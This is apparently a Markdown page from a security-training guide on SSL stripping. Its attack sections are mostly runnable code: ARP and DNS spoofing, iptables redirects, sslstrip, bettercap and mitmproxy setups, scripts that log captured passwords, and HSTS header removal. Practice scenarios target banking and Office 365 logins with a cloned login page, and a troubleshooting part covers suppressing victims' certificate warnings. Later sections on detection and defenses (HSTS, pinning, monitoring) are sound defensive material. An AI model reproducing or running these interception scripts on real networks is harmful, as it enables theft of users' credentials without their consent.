# 🔓 SSL Stripping Attacks

Complete guide to SSL/TLS stripping attacks - downgrading HTTPS to HTTP for credential capture.

---

## Table of Contents
- [Understanding SSL/TLS](#understanding-ssltls)
- [SSL Stripping Mechanism](#ssl-stripping-mechanism)
- [Attack Execution](#attack-execution)
- [Advanced Techniques](#advanced-techniques)
- [Detection Methods](#detection-methods)
- [Defense Strategies](#defense-strategies)

---

## Understanding SSL/TLS

### What is SSL/TLS?
SSL (Secure Sockets Layer) and TLS (Transport Layer Security) encrypt communications between clients and servers, preventing eavesdropping and tampering.

```
HTTPS Connection:
Client ←--[Encrypted Tunnel]--→ Server
   ↓                               ↓
  Port 443                      Port 443
```

### Why SSL/TLS Matters
- **Confidentiality**: Encrypts data in transit
- **Integrity**: Prevents tampering
- **Authentication**: Verifies server identity
- **Privacy**: Protects sensitive information

---

## SSL Stripping Mechanism

### How SSL Stripping Works

**Normal HTTPS Connection:**
```
Client → HTTP Request (port 80) → Server
Client ← 301 Redirect to HTTPS ← Server
Client → HTTPS Request (port 443) → Server
Client ← Encrypted Response ← Server
```

**With SSL Stripping:**
```
Client → HTTP Request → Attacker → HTTPS Request → Server
Client ← HTTP Response ← Attacker ← HTTPS Response ← Server

The attacker maintains HTTPS with server but serves HTTP to victim
```

### Key Concept
The attacker sits in the middle:
- **Client side**: HTTP (plaintext)
- **Server side**: HTTPS (encrypted)
- **Attacker**: Sees all plaintext data

### Prerequisites
1. MITM position established (ARP/DNS spoofing)
2. Traffic interception capability
3. SSL stripping tool running
4. IP forwarding enabled

---

## Attack Execution

### Method 1: Using sslstrip (Classic Tool)

#### Basic Setup
```bash
# Step 1: Enable IP forwarding
echo 1 > /proc/sys/net/ipv4/ip_forward
sysctl -w net.ipv4.ip_forward=1

# Step 2: Start ARP spoofing
arpspoof -i eth0 -t 192.168.1.100 192.168.1.1 &
arpspoof -i eth0 -t 192.168.1.1 192.168.1.100 &

# Step 3: Redirect HTTP traffic to sslstrip
iptables -t nat -A PREROUTING -p tcp --destination-port 80 -j REDIRECT --to-port 8080

# Step 4: Start sslstrip
sslstrip -l 8080 -w sslstrip.log

# Step 5: Monitor captured credentials
tail -f sslstrip.log
```

#### With Packet Capture
```bash
# Capture all traffic during attack
tcpdump -i eth0 -w sslstrip_capture.pcap &

# Start sslstrip
sslstrip -l 8080 -a -w sslstrip.log

# View captured credentials in real-time
tail -f sslstrip.log | grep -E "(password|user|login|email)"
```

#### Multiple Targets
```bash
# Create script for multiple victims
#!/bin/bash
GATEWAY="192.168.1.1"
TARGETS=("192.168.1.100" "192.168.1.101" "192.168.1.102")

# Enable forwarding
echo 1 > /proc/sys/net/ipv4/ip_forward

# Setup iptables
iptables -t nat -A PREROUTING -p tcp --dport 80 -j REDIRECT --to-port 8080

# Start sslstrip
sslstrip -l 8080 -w sslstrip.log &

# ARP spoof all targets
for target in "${TARGETS[@]}"; do
    arpspoof -i eth0 -t $target $GATEWAY &
    arpspoof -i eth0 -t $GATEWAY $target &
done

wait
```

### Method 2: Using Bettercap

#### Interactive Mode
```bash
# Start bettercap
sudo bettercap -iface eth0

# Inside bettercap console:
> net.probe on
> set arp.spoof.targets 192.168.1.100
> set http.proxy.sslstrip true
> set http.proxy.script /usr/share/bettercap/caplets/http-req-dump.js
> http.proxy on
> arp.spoof on
> net.sniff on
```

#### Caplet Script
```bash
# Create sslstrip.cap
cat > sslstrip.cap << 'EOF'
# Network discovery
net.probe on

# Configure ARP spoofing
set arp.spoof.targets 192.168.1.100
set arp.spoof.internal true
set arp.spoof.fullduplex true

# Configure SSL stripping
set http.proxy.sslstrip true
set http.proxy.address 0.0.0.0
set http.proxy.port 8080

# Logging
set http.proxy.script /usr/share/bettercap/caplets/http-req-dump.js
set net.sniff.verbose true
set net.sniff.local true
set net.sniff.output /tmp/sslstrip_capture.pcap

# Start attacks
http.proxy on
arp.spoof on
net.sniff on
EOF

# Run caplet
sudo bettercap -iface eth0 -caplet sslstrip.cap
```

#### Custom JavaScript Module
```javascript
// credential-logger.js
function onRequest(req, res) {
    if (req.Method == "POST") {
        var body = req.ReadBody();
        var keywords = ["password", "passwd", "pwd", "user", "login", "email"];
        
        for (var i = 0; i < keywords.length; i++) {
            if (body.toLowerCase().indexOf(keywords[i]) !== -1) {
                log("[CREDENTIAL] " + req.Client + " -> " + req.Hostname);
                log("[DATA] " + body);
                break;
            }
        }
    }
}
```

### Method 3: Using mitmproxy

#### Basic SSL Interception
```bash
# Install mitmproxy
sudo apt install mitmproxy

# Setup iptables
iptables -t nat -A PREROUTING -p tcp --dport 80 -j REDIRECT --to-port 8080
iptables -t nat -A PREROUTING -p tcp --dport 443 -j REDIRECT --to-port 8080

# Start ARP spoofing
arpspoof -i eth0 -t 192.168.1.100 -r 192.168.1.1 &

# Start mitmproxy in transparent mode
mitmproxy --mode transparent --showhost
```

#### With Custom Script
```python
# save_credentials.py
from mitmproxy import http
import re

def request(flow: http.HTTPFlow) -> None:
    if flow.request.method == "POST":
        body = flow.request.get_text()
        
        # Look for credentials
        patterns = {
            'password': r'(pass|pwd|password)=([^&]+)',
            'username': r'(user|username|login|email)=([^&]+)',
        }
        
        found_creds = {}
        for cred_type, pattern in patterns.items():
            match = re.search(pattern, body, re.IGNORECASE)
            if match:
                found_creds[cred_type] = match.group(2)
        
        if found_creds:
            print(f"\n[+] Credentials captured from {flow.request.host}")
            for key, value in found_creds.items():
                print(f"    {key}: {value}")
            
            # Save to file
            with open('/tmp/credentials.txt', 'a') as f:
                f.write(f"{flow.request.host}: {found_creds}\n")

# Run: mitmproxy --mode transparent -s save_credentials.py
```

### Method 4: Using Ettercap with SSL Dissection

#### Setup
```bash
# Edit ettercap config to enable SSL dissection
sudo nano /etc/ettercap/etter.conf

# Uncomment these lines:
# redir_command_on = "iptables -t nat -A PREROUTING -i %iface -p tcp --dport %port -j REDIRECT --to-port %rport"
# redir_command_off = "iptables -t nat -D PREROUTING -i %iface -p tcp --dport %port -j REDIRECT --to-port %rport"

# Launch ettercap
ettercap -T -q -i eth0 -M arp:remote /192.168.1.1// /192.168.1.100//
```

---

## Advanced Techniques

### Technique 1: HSTS Bypass

#### Understanding HSTS
HSTS (HTTP Strict Transport Security) forces browsers to use HTTPS. However, it can be bypassed on first visit.

```bash
# Attack before HSTS is cached
# The first visit is vulnerable

# OR use DNS spoofing to similar domain
# bank.com (HSTS) → bank-secure.com (no HSTS)
```

#### HSTS Preload Bypass
```bash
# Some domains are in HSTS preload list
# Check: https://hstspreload.org/

# Bypass: Use homograph attacks
# Example: Replace 'o' with '0' in domain
# paypal.com → paypa1.com (if you control DNS)
```

### Technique 2: Downgrade Attack
```bash
# Strip security headers
# Create mitmproxy script to remove HSTS headers

# remove_hsts.py
def response(flow):
    if 'Strict-Transport-Security' in flow.response.headers:
        del flow.response.headers['Strict-Transport-Security']
    if 'Content-Security-Policy' in flow.response.headers:
        del flow.response.headers['Content-Security-Policy']
```

### Technique 3: Fake SSL Certificates
```bash
# Generate self-signed certificate
openssl req -new -x509 -days 365 -nodes -out cert.pem -keyout key.pem

# Use with SSL proxy
mitmproxy --mode transparent --certs cert.pem
```

### Technique 4: Protocol Downgrade
```bash
# Force HTTP/1.0 to prevent modern security features
# Modify sslstrip or use custom proxy

# Strip upgrade headers
# Remove: Upgrade-Insecure-Requests header
```

---

## Detection Methods

### Method 1: Wireshark Analysis

#### Detection Filters
```
# Show HTTPS requests followed by HTTP
(http.request || tls.handshake.type == 1) && ip.src == VICTIM_IP

# Look for HTTP 301/302 redirects
http.response.code == 301 || http.response.code == 302

# SSL/TLS handshake failures
ssl.alert_message

# Check for downgrade
tls.handshake.version < 0x0303
```

#### Analysis Steps
```
1. Filter on victim's traffic: ip.addr == 192.168.1.100
2. Look for initial HTTPS request (port 443)
3. Check if subsequent packets use HTTP (port 80)
4. Verify certificate validation failures
5. Check for redirects from HTTPS to HTTP
```

### Method 2: Browser Detection

#### Manual Checks
```
1. Check URL bar - should show "https://" and padlock
2. Certificate warning - indicates MITM
3. Mixed content warning - HTTP on HTTPS page
4. Unexpected certificate issuer
5. Certificate domain mismatch
```

#### Developer Tools
```
1. Open DevTools (F12)
2. Network tab → Look for:
   - Mixed content warnings
   - Insecure requests (http:// on https:// page)
   - Certificate errors in console
3. Security tab → Check:
   - Certificate chain
   - Secure connection status
   - TLS version
```

### Method 3: Command Line Detection

#### Check Connection
```bash
# Verify HTTPS connection
curl -I https://bank.com

# Should see:
# HTTP/2 200 (or HTTP/1.1 200)
# strict-transport-security header

# With SSL strip, you'd see:
# HTTP/1.1 200 (no SSL)
# No security headers
```

#### Certificate Verification
```bash
# Check certificate
openssl s_client -connect bank.com:443

# Look for:
# Certificate chain
# Verify return code: 0 (ok)

# With MITM:
# Self-signed certificate
# Verify return code: 18 (self signed certificate)
```

### Method 4: Network Monitoring

#### Using tcpdump
```bash
# Capture and analyze
tcpdump -i eth0 -w capture.pcap 'tcp port 80 or tcp port 443'

# Look for:
# - Initial HTTPS attempt (port 443 SYN)
# - Followed by HTTP traffic (port 80)
# - Certificate negotiation failures
```

#### Using tshark
```bash
# Find HTTP on connections that should be HTTPS
tshark -r capture.pcap -Y "http && ip.src == 192.168.1.100"

# Check for redirects
tshark -r capture.pcap -Y "http.response.code == 301 || http.response.code == 302"

# Look for TLS alerts
tshark -r capture.pcap -Y "ssl.alert_message"
```

---

## Defense Strategies

### 1. HSTS (HTTP Strict Transport Security)

#### Server Configuration
```nginx
# Nginx
add_header Strict-Transport-Security "max-age=31536000; includeSubDomains; preload" always;

# Apache
Header always set Strict-Transport-Security "max-age=31536000; includeSubDomains; preload"
```

#### HSTS Preload
```
1. Go to hstspreload.org
2. Submit your domain
3. Wait for inclusion in browser preload lists
```

### 2. Force HTTPS

#### Server Redirect
```nginx
# Nginx - Force HTTPS
server {
    listen 80;
    server_name example.com;
    return 301 https://$server_name$request_uri;
}
```

#### Application Level
```javascript
// JavaScript redirect
if (location.protocol !== 'https:') {
    location.replace(`https:${location.href.substring(location.protocol.length)}`);
}
```

### 3. Certificate Pinning

#### Mobile App
```java
// Android example
CertificatePinner certificatePinner = new CertificatePinner.Builder()
    .add("example.com", "sha256/AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=")
    .build();

OkHttpClient client = new OkHttpClient.Builder()
    .certificatePinner(certificatePinner)
    .build();
```

### 4. Browser Extensions

#### HTTPS Everywhere
```bash
# Automatically upgrade HTTP to HTTPS
# Install: https://www.eff.org/https-everywhere
```

### 5. VPN Usage
```bash
# Use VPN to encrypt all traffic
# Prevents local network MITM
openvpn --config client.ovpn
```

### 6. Certificate Monitoring
```bash
# Monitor certificate changes
#!/bin/bash
DOMAIN="bank.com"
FINGERPRINT=$(echo | openssl s_client -connect $DOMAIN:443 2>/dev/null | \
              openssl x509 -fingerprint -noout | cut -d'=' -f2)

if [ "$FINGERPRINT" != "$EXPECTED_FINGERPRINT" ]; then
    echo "WARNING: Certificate changed for $DOMAIN"
fi
```

---

## Key Indicators of Compromise

### Traffic Indicators
- ✓ HTTPS requests followed by HTTP responses
- ✓ HTTP 301/302 redirects from HTTPS to HTTP
- ✓ Missing security headers (HSTS, CSP)
- ✓ TLS handshake failures
- ✓ Certificate validation errors

### Browser Indicators
- ✓ Missing padlock icon in address bar
- ✓ "Not Secure" warning in URL bar
- ✓ Certificate warnings
- ✓ Mixed content warnings
- ✓ Unexpected certificate issuer

### Network Indicators
- ✓ Traffic on port 80 for known HTTPS sites
- ✓ Self-signed certificates for public sites
- ✓ Certificate subject doesn't match domain
- ✓ Unusual certificate chain
- ✓ Short certificate validity period

---

## Practice Scenarios

### Scenario 1: Banking Credential Capture
```bash
# Target: Capture online banking credentials

# 1. Setup fake bank site (HTTP)
python3 -m http.server 80 -d /var/www/html/fake_bank &

# 2. DNS spoof
echo "192.168.1.50 bank.com login.bank.com" > hosts.txt
dnsspoof -i eth0 -f hosts.txt &

# 3. ARP spoof
arpspoof -i eth0 -t 192.168.1.100 -r 192.168.1.1 &

# 4. SSL strip
iptables -t nat -A PREROUTING -p tcp --dport 80 -j REDIRECT --to-port 8080
sslstrip -l 8080 -w credentials.log

# 5. Monitor
tail -f credentials.log
```

### Scenario 2: Corporate Email Interception
```bash
# Target: Office 365 credentials

# 1. Clone Office 365 login
wget -r -p -k https://login.microsoftonline.com

# 2. Setup web server
cd login.microsoftonline.com
python3 -m http.server 80 &

# 3. Configure DNS spoof
echo "192.168.1.50 login.microsoftonline.com" > hosts.txt

# 4. Launch attack
# (ARP + DNS + SSL strip as above)
```

---

## Troubleshooting

**SSL stripping not capturing HTTPS**
```bash
# Check 1: Verify iptables rules
iptables -t nat -L -n -v

# Check 2: Ensure sslstrip is listening
netstat -tulpn | grep 8080

# Check 3: Check if site uses HSTS
curl -I https://target.com | grep -i strict

# Check 4: Verify ARP poisoning
arp -a | grep TARGET_IP
```

**Victims see certificate warnings**
```bash
# This means SSL stripping failed
# Browser connected directly via HTTPS

# Solutions:
# 1. Catch initial HTTP connection
# 2. Use DNS spoofing to HTTP-only subdomain
# 3. Wait for victim to type http:// explicitly
```

**iptables rules not working**
```bash
# Reset and reapply
iptables -t nat -F
iptables -t nat -A PREROUTING -p tcp --dport 80 -j REDIRECT --to-port 8080

# Verify
iptables -t nat -L PREROUTING -n -v
```

---

[← Back to DNS Spoofing](./DNS-Spoofing-Attacks.md) | [Next: Detection Methods →](./Detection-Methods.md)
